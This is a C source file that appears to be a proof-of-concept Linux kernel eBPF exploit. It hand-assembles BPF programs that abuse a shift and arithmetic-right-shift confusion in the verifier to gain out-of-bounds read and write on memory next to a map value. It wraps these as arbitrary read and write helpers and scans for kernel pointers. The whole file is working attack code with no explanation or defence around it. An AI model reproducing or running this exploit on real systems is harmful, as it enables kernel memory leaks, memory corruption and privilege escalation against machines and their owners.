#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <errno.h>
#include <sys/syscall.h>
#include <linux/bpf.h>

#define I(c,d,s,o,i) ((struct bpf_insn){.code=c,.dst_reg=d,.src_reg=s,.off=o,.imm=i})

int mfd;
char log_buf[16384];

int bpf_(int c, union bpf_attr *a, int s) {
    return syscall(__NR_bpf, c, a, s);
}

int map_c() {
    union bpf_attr a = {.map_type = 2, .key_size = 4, .value_size = 0x100, .max_entries = 1};
    return bpf_(0, &a, sizeof(a));
}

int map_u(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(2, &a, sizeof(a));
}

int map_l(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(1, &a, sizeof(a));
}

int prog_l(struct bpf_insn *p, int n) {
    union bpf_attr a = {
        .prog_type = 1, .insns = (uint64_t)p, .insn_cnt = n,
        .license = (uint64_t)"GPL", .log_level = 2,
        .log_size = sizeof(log_buf), .log_buf = (uint64_t)log_buf
    };
    int r = bpf_(5, &a, sizeof(a));
    if (r < 0) printf("ERR:%d\n%s\n", errno, log_buf);
    return r;
}

int prog_r(int f) {
    char d[64] = {0};
    union bpf_attr a = {.test.prog_fd = f, .test.data_in = (uint64_t)d,
                        .test.data_size_in = 64, .test.repeat = 1};
    return bpf_(10, &a, sizeof(a));
}

/*
 * OOB read using map_lookup_elem and ARSH confusion
 */
int oob_read(int64_t off) {
    int n = 0;
    struct bpf_insn p[64];

    /* Store key = 0 on stack */
    p[n++] = I(0x62, 10, 0, -4, 0);  /* stxw [fp-4], 0 */

    /* r1 = map_fd (BPF_LD_IMM64 with src_reg=1 for map fd) */
    p[n++] = I(0x18, 1, 1, 0, mfd);  /* ld_imm64 low */
    p[n++] = I(0x00, 0, 0, 0, 0);    /* ld_imm64 high */

    /* r2 = fp - 4 */
    p[n++] = I(0xbf, 2, 10, 0, 0);   /* mov r2, fp */
    p[n++] = I(0x07, 2, 0, 0, -4);   /* add r2, -4 */

    /* call map_lookup_elem */
    p[n++] = I(0x85, 0, 0, 0, 1);    /* call #1 */

    /* if r0 == 0 goto end (need to calculate offset) */
    int jmp_idx = n;
    p[n++] = I(0x15, 0, 0, 0, 0);    /* jeq r0, 0, +N (fill in later) */

    /* r6 = r0 (map value ptr) */
    p[n++] = I(0xbf, 6, 0, 0, 0);    /* mov r6, r0 */

    /* r7 = *(u64 *)(r6 + 0) (shift amount from map) */
    p[n++] = I(0x79, 7, 6, 0, 0);    /* ldxdw r7, [r6+0] */

    /* r7 &= 0x3F (bound to [0, 63]) */
    p[n++] = I(0x57, 7, 0, 0, 0x3F); /* and r7, 0x3F */

    /* r8 = 1 */
    p[n++] = I(0xb7, 8, 0, 0, 1);    /* mov r8, 1 */

    /* r8 <<= r7 (VARIABLE SHIFT - this is the bug!) */
    p[n++] = I(0x6f, 8, 7, 0, 0);    /* lsh r8, r7 */

    /* r9 = 63 */
    p[n++] = I(0xb7, 9, 0, 0, 63);   /* mov r9, 63 */

    /* r8 s>>= r9 (ARSH by 63: 0 if positive, -1 if negative) */
    p[n++] = I(0xcf, 8, 9, 0, 0);    /* arsh r8, r9 */

    /* Build offset: r1 = off_low, r2 = off_high << 32 */
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF)); /* mov r1, off_low */
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF)); /* mov r2, off_high */
    p[n++] = I(0x67, 2, 0, 0, 32);   /* lsh r2, 32 */
    p[n++] = I(0x4f, 1, 2, 0, 0);    /* or r1, r2 */

    /* r8 &= r1 (0 or offset) */
    p[n++] = I(0x5f, 8, 1, 0, 0);    /* and r8, r1 */

    /* r6 += r8 (add offset to ptr) */
    p[n++] = I(0x0f, 6, 8, 0, 0);    /* add r6, r8 */

    /* r7 = *(u64 *)(r6 + 0) (OOB read) */
    p[n++] = I(0x79, 7, 6, 0, 0);    /* ldxdw r7, [r6+0] */

    /* Need to get map ptr again to store result */
    /* r1 = map_fd */
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);

    /* r2 = fp - 4 */
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);

    /* call map_lookup_elem */
    p[n++] = I(0x85, 0, 0, 0, 1);

    /* if r0 == 0 goto end */
    int jmp2_idx = n;
    p[n++] = I(0x15, 0, 0, 0, 0);

    /* Store r7 (read result) to map[8] */
    p[n++] = I(0x7b, 0, 7, 8, 0);    /* stxdw [r0+8], r7 */

    /* Store r8 (offset used) to map[16] */
    p[n++] = I(0x7b, 0, 8, 16, 0);   /* stxdw [r0+16], r8 */

    /* End: r0 = 0, exit */
    int end_idx = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);    /* mov r0, 0 */
    p[n++] = I(0x95, 0, 0, 0, 0);    /* exit */

    /* Fix up jump offsets */
    p[jmp_idx].off = end_idx - jmp_idx - 1;
    p[jmp2_idx].off = end_idx - jmp2_idx - 1;

    return prog_l(p, n);
}

int oob_write(int64_t off, uint64_t val) {
    int n = 0;
    struct bpf_insn p[64];

    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int jmp_idx = n;
    p[n++] = I(0x15, 0, 0, 0, 0);

    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);

    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);

    /* Build value to write */
    p[n++] = I(0xb7, 3, 0, 0, (int32_t)(val & 0xFFFFFFFF));
    p[n++] = I(0xb7, 4, 0, 0, (int32_t)((val >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 4, 0, 0, 32);
    p[n++] = I(0x4f, 3, 4, 0, 0);

    /* Write */
    p[n++] = I(0x7b, 6, 3, 0, 0);

    int end_idx = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);

    p[jmp_idx].off = end_idx - jmp_idx - 1;

    return prog_l(p, n);
}

uint64_t arb_read(int64_t off) {
    uint32_t k = 0;
    uint64_t v[32] = {0};
    v[0] = 63;
    map_u(&k, v);

    int fd = oob_read(off);
    if (fd < 0) return 0;

    prog_r(fd);
    close(fd);

    map_l(&k, v);
    return v[1];
}

void arb_write(int64_t off, uint64_t val) {
    uint32_t k = 0;
    uint64_t v[32] = {0};
    v[0] = 63;
    map_u(&k, v);

    int fd = oob_write(off, val);
    if (fd < 0) return;

    prog_r(fd);
    close(fd);
}

int main() {
    printf("=== eBPF OOB Exploit ===\n");

    mfd = map_c();
    if (mfd < 0) {
        perror("map_create");
        return 1;
    }
    printf("[+] Map fd: %d\n", mfd);

    printf("[*] Testing OOB read at offset 0...\n");
    uint64_t v = arb_read(0);
    printf("    Result: 0x%lx\n", v);

    printf("[*] Testing OOB read at offset 0x100...\n");
    v = arb_read(0x100);
    printf("    Result: 0x%lx\n", v);

    if (v != 0) {
        printf("[*] Got non-zero value, scanning more...\n");
        for (int64_t o = 0; o < 0x2000; o += 8) {
            v = arb_read(o);
            if ((v & 0xFFFF000000000000ULL) == 0xFFFF000000000000ULL) {
                printf("    [+] Kernel ptr at +0x%lx: 0x%lx\n", o, v);
            }
        }
    }

    close(mfd);
    return 0;
}
